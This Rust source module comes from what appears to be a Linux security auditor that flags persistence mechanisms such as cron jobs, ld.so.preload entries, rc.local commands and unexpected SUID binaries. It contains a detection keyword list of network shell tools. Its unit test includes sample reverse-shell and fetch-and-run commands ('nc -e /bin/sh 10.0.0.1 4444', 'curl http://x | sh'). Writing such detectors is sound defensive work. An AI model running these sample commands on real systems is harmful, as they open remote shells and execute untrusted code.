//! Persistence mechanisms attackers use: cron, systemd timers, rc.local,
//! profile.d, ld.so.preload, and unexpected SUID/SGID binaries.
//!
//! Caller: `checks::run_all`.

use super::Ctx;
use crate::model::{Finding, Severity};
use crate::util;

pub fn run(_ctx: &Ctx, out: &mut Vec<Finding>) {
    cron(out);
    ld_preload(out);
    rc_local(out);
    profile_d(out);
    suid(out);
    world_writable_sensitive(out);
}

/// Sensitive files that must never be world-writable. A world-writable one
/// lets any user grant themselves access, so it is a high-severity finding.
fn world_writable_sensitive(out: &mut Vec<Finding>) {
    const FILES: &[&str] = &[
        "/etc/passwd",
        "/etc/shadow",
        "/etc/group",
        "/etc/gshadow",
        "/etc/sudoers",
        "/etc/crontab",
        "/etc/ssh/sshd_config",
        "/root/.ssh/authorized_keys",
    ];
    for f in FILES {
        if util::world_writable(f) {
            let mode = util::mode_of(f).map(|m| format!("{:o}", m & 0o7777)).unwrap_or_default();
            out.push(
                Finding::new(
                    Severity::High,
                    "persistence",
                    "World-writable sensitive file",
                    format!("{} (mode {})", f, mode),
                )
                .with_fix(format!("Restore safe perms, e.g. chmod 644 {} (600 for shadow)", f)),
            );
        }
    }
}

fn cron(out: &mut Vec<Finding>) {
    // System crontab + drop-in dirs + per-user spools.
    let files = [
        "/etc/crontab",
        "/etc/cron.d",
        "/etc/cron.hourly",
        "/etc/cron.daily",
        "/etc/cron.weekly",
        "/etc/cron.monthly",
        "/etc/anacrontab",
        // Alpine: /var/spool/cron/crontabs is a symlink to /etc/crontabs.
        "/etc/crontabs",
        "/etc/periodic/15min",
        "/etc/periodic/hourly",
        "/etc/periodic/daily",
        "/etc/periodic/weekly",
        "/etc/periodic/monthly",
        "/var/spool/cron",
        "/var/spool/cron/crontabs",
        "/var/spool/cron/tabs", // SUSE
    ];
    for path in files {
        if !util::exists(path) {
            continue;
        }
        let md = std::fs::symlink_metadata(path);
        let is_dir = md.map(|m| m.is_dir()).unwrap_or(false);
        if is_dir {
            for name in util::list_dir(path) {
                let full = format!("{}/{}", path, name);
                report_cron_file(&full, out);
            }
        } else {
            report_cron_file(path, out);
        }
    }
}

/// True if a scheduled command pulls from the network or spawns a shell.
pub(super) fn is_suspicious_command(command: &str) -> bool {
    let low = command.to_lowercase();
    // `nc` must be a whole word: "rsync " and "sync " also end in "nc ".
    low.split(|c: char| !c.is_ascii_alphanumeric()).any(|w| w == "nc")
        || ["curl", "wget", "ncat", "/dev/tcp", "bash -i", "base64", "python -c", "perl -e"]
            .iter()
            .any(|n| low.contains(n))
}

fn report_cron_file(path: &str, out: &mut Vec<Finding>) {
    let Some(text) = util::read_file(path) else {
        return;
    };
    let active: Vec<&str> = text
        .lines()
        .map(|l| l.trim())
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .collect();
    if active.is_empty() {
        return;
    }
    // Louder if the job pulls from the network or spawns a shell.
    let suspicious = active.iter().any(|l| is_suspicious_command(l));
    let sev = if suspicious { Severity::High } else { Severity::Low };
    let mut f = Finding::new(
        sev,
        "persistence",
        "Cron job present",
        format!("{} -> {}", path, active.join(" ; ")),
    );
    if suspicious {
        f = f.with_fix(
            "Job fetches from network or spawns a shell; verify it is legitimate".to_string(),
        );
    }
    out.push(f);
}

fn ld_preload(out: &mut Vec<Finding>) {
    if let Some(text) = util::read_file("/etc/ld.so.preload") {
        let t = text.trim();
        if !t.is_empty() {
            out.push(
                Finding::new(
                    Severity::Critical,
                    "persistence",
                    "/etc/ld.so.preload is non-empty",
                    t.replace('\n', ", "),
                )
                .with_fix(
                    "This forces libraries into every process; a classic rootkit hook. Verify each entry."
                        .to_string(),
                ),
            );
        }
    }
    // LD_PRELOAD exported in shell profiles.
    for p in ["/etc/environment", "/etc/profile"] {
        if let Some(text) = util::read_file(p) {
            for line in text.lines() {
                if line.contains("LD_PRELOAD") && !line.trim_start().starts_with('#') {
                    out.push(Finding::new(
                        Severity::High,
                        "persistence",
                        "LD_PRELOAD set in profile",
                        format!("{}: {}", p, line.trim()),
                    ));
                }
            }
        }
    }
}

fn rc_local(out: &mut Vec<Finding>) {
    for p in ["/etc/rc.local", "/etc/rc.d/rc.local"] {
        if let Some(text) = util::read_file(p) {
            let active: Vec<&str> = text
                .lines()
                .map(|l| l.trim())
                .filter(|l| {
                    !l.is_empty()
                        && !l.starts_with('#')
                        && *l != "exit 0"
                        && !l.starts_with("#!")
                })
                .collect();
            if !active.is_empty() {
                out.push(Finding::new(
                    Severity::Medium,
                    "persistence",
                    "rc.local contains commands",
                    format!("{}: {}", p, active.join(" ; ")),
                ));
            }
        }
    }
    // Alpine local.d
    for name in util::list_dir("/etc/local.d") {
        if name.ends_with(".start") {
            out.push(Finding::new(
                Severity::Low,
                "persistence",
                "Alpine local.d startup script",
                format!("/etc/local.d/{}", name),
            ));
        }
    }
}

fn profile_d(out: &mut Vec<Finding>) {
    // Recently written profile scripts are worth a glance; list them as INFO.
    let names = util::list_dir("/etc/profile.d");
    if !names.is_empty() {
        out.push(Finding::new(
            Severity::Info,
            "persistence",
            "/etc/profile.d scripts",
            names.join(", "),
        ));
    }
}

/// Baseline set of SUID binaries expected on a stock system. Anything outside
/// this list is reported for review (not necessarily malicious).
fn expected_suid(path: &str) -> bool {
    let base = path.rsplit('/').next().unwrap_or(path);
    const OK: &[&str] = &[
        "sudo", "su", "passwd", "chsh", "chfn", "newgrp", "gpasswd", "mount",
        "umount", "ping", "ping6", "pkexec", "fusermount", "fusermount3",
        "ssh-keysign", "unix_chkpwd", "pam_timestamp_check", "polkit-agent-helper-1",
        "chage", "expiry", "crontab", "at", "dbus-daemon-launch-helper",
        "write", "wall", "bwrap", "newuidmap", "newgidmap", "sg", "login",
        "ksu", "mount.cifs", "mount.nfs", "umount.nfs", "chrome-sandbox",
        "mount.nfs4", "pppd", "Xorg.wrap", "snap-confine", "utempter",
    ];
    OK.contains(&base)
}

fn suid(out: &mut Vec<Finding>) {
    // Walk a bounded set of dirs where binaries live; avoid full-fs recursion.
    let roots = [
        "/bin", "/sbin", "/usr/bin", "/usr/sbin", "/usr/local/bin",
        "/usr/local/sbin", "/usr/libexec", "/opt",
    ];
    let mut unexpected = Vec::new();
    for root in roots {
        walk_suid(root, 0, &mut unexpected);
    }
    for path in unexpected {
        // Shells and interpreters as SUID are the dangerous ones.
        let base = path.rsplit('/').next().unwrap_or(&path);
        let dangerous = matches!(
            base,
            "bash" | "sh" | "dash" | "zsh" | "ash" | "ksh" | "python" | "python3"
                | "perl" | "ruby" | "php" | "find" | "vim" | "nano" | "awk" | "nmap"
                | "cp" | "env" | "tar"
        );
        let sev = if dangerous { Severity::Critical } else { Severity::Medium };
        let mut f = Finding::new(sev, "persistence", "Unexpected SUID/SGID binary", path.clone());
        if dangerous {
            f = f.with_fix(
                "SUID shell/interpreter grants trivial root; remove the bit: chmod u-s <file>"
                    .to_string(),
            );
        }
        out.push(f);
    }
}

fn walk_suid(dir: &str, depth: u32, out: &mut Vec<String>) {
    if depth > 3 {
        return;
    }
    let Ok(rd) = std::fs::read_dir(dir) else {
        return;
    };
    for entry in rd.flatten() {
        let path = entry.path();
        let Ok(md) = path.symlink_metadata() else {
            continue;
        };
        if md.file_type().is_symlink() {
            continue;
        }
        if md.is_dir() {
            walk_suid(&path.to_string_lossy(), depth + 1, out);
            continue;
        }
        use std::os::unix::fs::MetadataExt;
        let mode = md.mode();
        // SUID (04000) or SGID (02000) on a regular file.
        if (mode & 0o4000 != 0 || mode & 0o2000 != 0) && md.is_file() {
            let p = path.to_string_lossy().into_owned();
            if !expected_suid(&p) {
                out.push(p);
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn suspicious_command_matches_nc_as_a_word() {
        assert!(is_suspicious_command("* * * * * root nc -e /bin/sh 10.0.0.1 4444"));
        assert!(is_suspicious_command("/usr/bin/nc 10.0.0.1 4444"));
        assert!(is_suspicious_command("curl http://x | sh"));
        assert!(!is_suspicious_command("0 3 * * * root rsync -a /srv /backup"));
        assert!(!is_suspicious_command("/bin/sync && true"));
    }
}
